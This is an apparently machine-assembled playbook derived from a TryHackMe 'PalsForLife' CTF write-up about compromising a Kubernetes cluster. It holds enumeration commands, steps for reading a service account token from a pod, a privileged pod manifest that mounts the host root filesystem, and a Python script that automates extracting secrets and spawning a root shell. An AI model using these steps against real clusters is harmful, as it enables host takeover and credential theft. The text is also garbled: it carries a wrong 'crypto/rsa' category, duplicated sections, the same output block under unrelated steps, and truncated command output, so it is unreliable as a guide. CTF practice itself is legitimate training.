# Gitea: Git with a cup of tea

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7FF7A1D562F14976`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/PalsForLife/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/PalsForLife/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe PalsForLife room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe PalsForLife room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Gitea: Git with a cup of tea and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HTTPS on Port 10250
- Kube-apiserver on Port 6443
- Kubelet API on Port 10250
- git to root

## Tools

nmap, gobuster, dirb, curl, wget, netcat, socat, python, strings, file, john, git

## Phases

### analysis: HTTPS on Port 10250

https://{target_ip}:10250/: Gobuster: All of them are "Unauthorized". Take a step back. Since we found several kubernete services, we can try to exploit them. First, we need to identifiy what those ports are: Ports | Description 6443 | Kubernetes API port 10250 | HTTPS API which allows full mode access 30000-32767 | Proxy to the services

**Expected:** 404 page not found
...
┌──(root💀siunam)-[~/ctf/thm/ctf/PalsForLife]
└─# gobuster dir -u https://$RHOSTS:10250/ -w /usr/share/wordlists/dirb/big.txt -t 100 -k
[...]
/attach (Status: 401) [Size: 12]
/exec (Status: 401) [Size: 12]
/logs (Status: 301) [Size: 41] [--> /logs/]
/metrics (Status: 401) [Size: 12] 
/pods (Status: 401) [Size: 12] 
/run (Status: 401) [Size: 12] 
/stats (Status: 301) [Size: 42] [--> /stats/]

### analysis: Kube-apiserver on Port 6443

This is the API Kubernetes service the administrators talks with usually using the tool kubectl. Common ports: 6443 and 443, but also 8443 in minikube and 8080 as insecure. We can see that the response is Unauthorized, which means the kube-apiserver API endpoints are forbidden to anonymous access.

Documented artifact:
┌──(root💀siunam)-[~/ctf/thm/ctf/PalsForLife]
└─# curl -k https://$RHOSTS:6443/api/v1 
{
 "kind": "Status",
 "apiVersion": "v1",
 "metadata": {
 
 },
 "status": "Failure",
 "message": "Unauthorized",
 "reason": "Unauthorized",
 "code": 401
}

### analysis: Kubelet API on Port 10250

This service run in every node of the cluster. It's the service that will control the pods inside the node. It talks with the kube-apiserver. If the response is Unauthorized then it requires authentication, which means we can't exploit it. Hmm... Looks like we couldn't gain initial foothold in kubernetes. Let's go back to where we found a password. In HTTP on port 30180, we found a base64 string, decoded it into a PDF file, cracked it's protected password and found a password. Maybe we can login

**Expected:** ┌──(root💀siunam)-[~/ctf/thm/ctf/PalsForLife]
└─# curl -k https://$RHOSTS:10250/pods 
Unauthorized

### analysis: git to root

Since we inside the machine, we can now abuse kubernetes. Service Account Tokens: ServiceAccount is an object managed by Kubernetes and used to provide an identity for processes that run in a pod. Every service account has a secret related to it and this secret contains a bearer token. This is a JSON Web Token (JWT), a method for representing claims securely between two parties. Usually one of the directories: /run/secrets/kubernetes.io/serviceaccount /var/run/secrets/kubernetes.io/serviceaccoun

Documented artifact:
apiVersion: v1
kind: Pod
metadata:
 name: pod
 labels:
 app: pod
spec:
 containers:
 - name: pod
 image: gitea/gitea:1.5.1
 imagePullPolicy: IfNotPresent
 volumeMounts:
 - name: hostvolume
 mountPath: /pod
 ports:
 - containerPort: 80
 securityContext:
 privileged: true
 volumes:
 - name: hostvolume
 hostPath:
 path: /

**Expected:** bash-4.4$ ls -lah /run/secrets/kubernetes.io/serviceaccount/
total 4
drwxrwxrwt 3 root root 140 Sep 3 06:50 .
drwxr-xr-x 3 root root 4.0K Sep 3 06:51 ..
drwxr-xr-x 2 root root 100 Sep 3 06:50 ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 31 Sep 3 06:50 ..data -> ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 13 Sep 3 06:50 ca.crt -> ..data/ca.crt
lrwxrwxrwx 1 root root 16 Sep 3 06:50 namespace -> ..data/namespace
lrwxrwxrwx 1 root root 12 Sep 3 06:50 token -> ..data/token

bash-4.4$ ls -lah /var/run/secrets/kubernetes.io/serviceaccount
total 4
drwxrwxrwt 3 root root 140 Sep 3 06:50 .
drwxr-xr-x 3 root root 4.0K Sep 3 06:51 ..
drwxr-xr-x 2 root root 100 Sep 3 06:50 ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 31 Sep 3 06:50 ..data -> ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 13 Sep 3 06:50 ca.crt -> ..data/ca.crt
lrwxrwxrwx 1 root root 16 Sep 3 06:50 namespace -> ..data/namespace
lrwxrwxrwx 1 root root 12 Sep 3 06:50 token -> ..data/token
...
bash-4.4$ cat token
{Redacted_Token}
...
┌──(root💀siunam)-[~/ctf/thm/ctf/PalsForLife]
└─# kubectl --server https://$RHOSTS:6443 --token {Redacted_Token} --insecure-skip-tls-verify auth can-i --list
Resour

### analysis: git to root (command 2)

Since we inside the machine, we can now abuse kubernetes. Service Account Tokens: ServiceAccount is an object managed by Kubernetes and used to provide an identity for processes that run in a pod. Every service account has a secret related to it and this secret contains a bearer token. This is a JSON Web Token (JWT), a method for representing claims securely between two parties. Usually one of the directories: /run/secrets/kubernetes.io/serviceaccount /var/run/secrets/kubernetes.io/serviceaccoun

Documented artifact:
┌──(root💀siunam)-[~/ctf/thm/ctf/PalsForLife]
└─# kubectl --server https://$RHOSTS:6443 --token {Redacted_Token} --insecure-skip-tls-verify create -f pod.yaml 
pod/pod created

**Expected:** bash-4.4$ ls -lah /run/secrets/kubernetes.io/serviceaccount/
total 4
drwxrwxrwt 3 root root 140 Sep 3 06:50 .
drwxr-xr-x 3 root root 4.0K Sep 3 06:51 ..
drwxr-xr-x 2 root root 100 Sep 3 06:50 ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 31 Sep 3 06:50 ..data -> ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 13 Sep 3 06:50 ca.crt -> ..data/ca.crt
lrwxrwxrwx 1 root root 16 Sep 3 06:50 namespace -> ..data/namespace
lrwxrwxrwx 1 root root 12 Sep 3 06:50 token -> ..data/token

bash-4.4$ ls -lah /var/run/secrets/kubernetes.io/serviceaccount
total 4
drwxrwxrwt 3 root root 140 Sep 3 06:50 .
drwxr-xr-x 3 root root 4.0K Sep 3 06:51 ..
drwxr-xr-x 2 root root 100 Sep 3 06:50 ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 31 Sep 3 06:50 ..data -> ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 13 Sep 3 06:50 ca.crt -> ..data/ca.crt
lrwxrwxrwx 1 root root 16 Sep 3 06:50 namespace -> ..data/namespace
lrwxrwxrwx 1 root root 12 Sep 3 06:50 token -> ..data/token
...
bash-4.4$ cat token
{Redacted_Token}
...
┌──(root💀siunam)-[~/ctf/thm/ctf/PalsForLife]
└─# kubectl --server https://$RHOSTS:6443 --token {Redacted_Token} --insecure-skip-tls-verify auth can-i --list
Resour

### analysis: git to root (command 3)

Since we inside the machine, we can now abuse kubernetes. Service Account Tokens: ServiceAccount is an object managed by Kubernetes and used to provide an identity for processes that run in a pod. Every service account has a secret related to it and this secret contains a bearer token. This is a JSON Web Token (JWT), a method for representing claims securely between two parties. Usually one of the directories: /run/secrets/kubernetes.io/serviceaccount /var/run/secrets/kubernetes.io/serviceaccoun

```py
#!/usr/bin/env python3

import argparse
import os
from colorama import Fore, init
import time

init(autoreset=True)

parser = argparse.ArgumentParser(description="This is an semiautomated python script that enumerating kubernetes cluster in 'PalsForLife' room in TryHackMe.")
parser.add_argument("-t", "--token", help="Service account token")
parser.add_argument("-u", "--url", help="The target machine's URL. E.g. https://{target_ip}")
parser.add_argument("-p", "--port", help="The port of the URL")
args = parser.parse_args()

def get_auth():
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify auth can-i --list"
 os.system(command)

def get_res():
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify api-resources --namespaced=true "
 os.system(command)

def get_name(resource):
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify get {resource} --all-namespaces"
 os.system(command)

def ext_name(resource, name, namespace):
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify get {resource} {name} -n {namespace} -o yaml"
 os.system(command)

def createpod():
 print(Fore.CYAN + "Creating pod.yaml...")
 os.system("""echo 'apiVersion: v1
kind: Pod
metadata:
 name: pod
 labels:
 app: pod
spec:
 containers:
 - name: pod
 image: gitea/gitea:1.5.1
 imagePullPolicy: IfNotPresent
 volumeMounts:
 - name: hostvolume
 mountPath: /pod
 ports:
 - containerPort: 80
 securityContext:
 privileged: true
 volumes:
 - name: hostvolume
 hostPath:
 path: /' > pod.yaml
 """)
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify create -f pod.yaml"
 os.system(command)

def spawnshell():
 print(Fore.CYAN + "-" * 10 + "Spawning a Root Shell :D" + "-" * 10)
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify exec --tty --stdin pod '/bin/bash'"
 os.system(command)

print(Fore.CYAN + "-" * 10 + "Part 1: Getting Current Privileges" + "-" * 10)
get_auth()

print(Fore.CYAN + "-" * 10 + "Part 2: Getting Supported Resources" + "-" * 10)
get_res()

print(Fore.CYAN + "-" * 10 + "Part 3: Getting Resource" + "-" * 10)
res = input("Which resources you want? E.g. secrets\n")
get_name(res)

print(Fore.CYAN + "-" * 10 + "Part 4: Extracting Name" + "-" * 10)
name = input("Which name you want? E.g. flag3\n")
namespace = input("Which namespace you want? E.g. kube-system\n")
ext_name(res, name, namespace)

print(Fore.CYAN + "-" * 10 + "Part 5: Spawning a Root Shell(Optional)" + "-" * 10)
revshell = input("Do you need to spawn a root shell? Y/N\n")

if revshell == "Y":
 createpod()
 time.sleep(2)
 spawnshell()
else:
 print(Fore.CYAN + "Bye!")
 exit()
```

**Expected:** bash-4.4$ ls -lah /run/secrets/kubernetes.io/serviceaccount/
total 4
drwxrwxrwt 3 root root 140 Sep 3 06:50 .
drwxr-xr-x 3 root root 4.0K Sep 3 06:51 ..
drwxr-xr-x 2 root root 100 Sep 3 06:50 ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 31 Sep 3 06:50 ..data -> ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 13 Sep 3 06:50 ca.crt -> ..data/ca.crt
lrwxrwxrwx 1 root root 16 Sep 3 06:50 namespace -> ..data/namespace
lrwxrwxrwx 1 root root 12 Sep 3 06:50 token -> ..data/token

bash-4.4$ ls -lah /var/run/secrets/kubernetes.io/serviceaccount
total 4
drwxrwxrwt 3 root root 140 Sep 3 06:50 .
drwxr-xr-x 3 root root 4.0K Sep 3 06:51 ..
drwxr-xr-x 2 root root 100 Sep 3 06:50 ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 31 Sep 3 06:50 ..data -> ..2022_09_03_06_50_46.766033269
lrwxrwxrwx 1 root root 13 Sep 3 06:50 ca.crt -> ..data/ca.crt
lrwxrwxrwx 1 root root 16 Sep 3 06:50 namespace -> ..data/namespace
lrwxrwxrwx 1 root root 12 Sep 3 06:50 token -> ..data/token
...
bash-4.4$ cat token
{Redacted_Token}
...
┌──(root💀siunam)-[~/ctf/thm/ctf/PalsForLife]
└─# kubectl --server https://$RHOSTS:6443 --token {Redacted_Token} --insecure-skip-tls-verify auth can-i --list
Resour

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/PalsForLife/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/PalsForLife/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
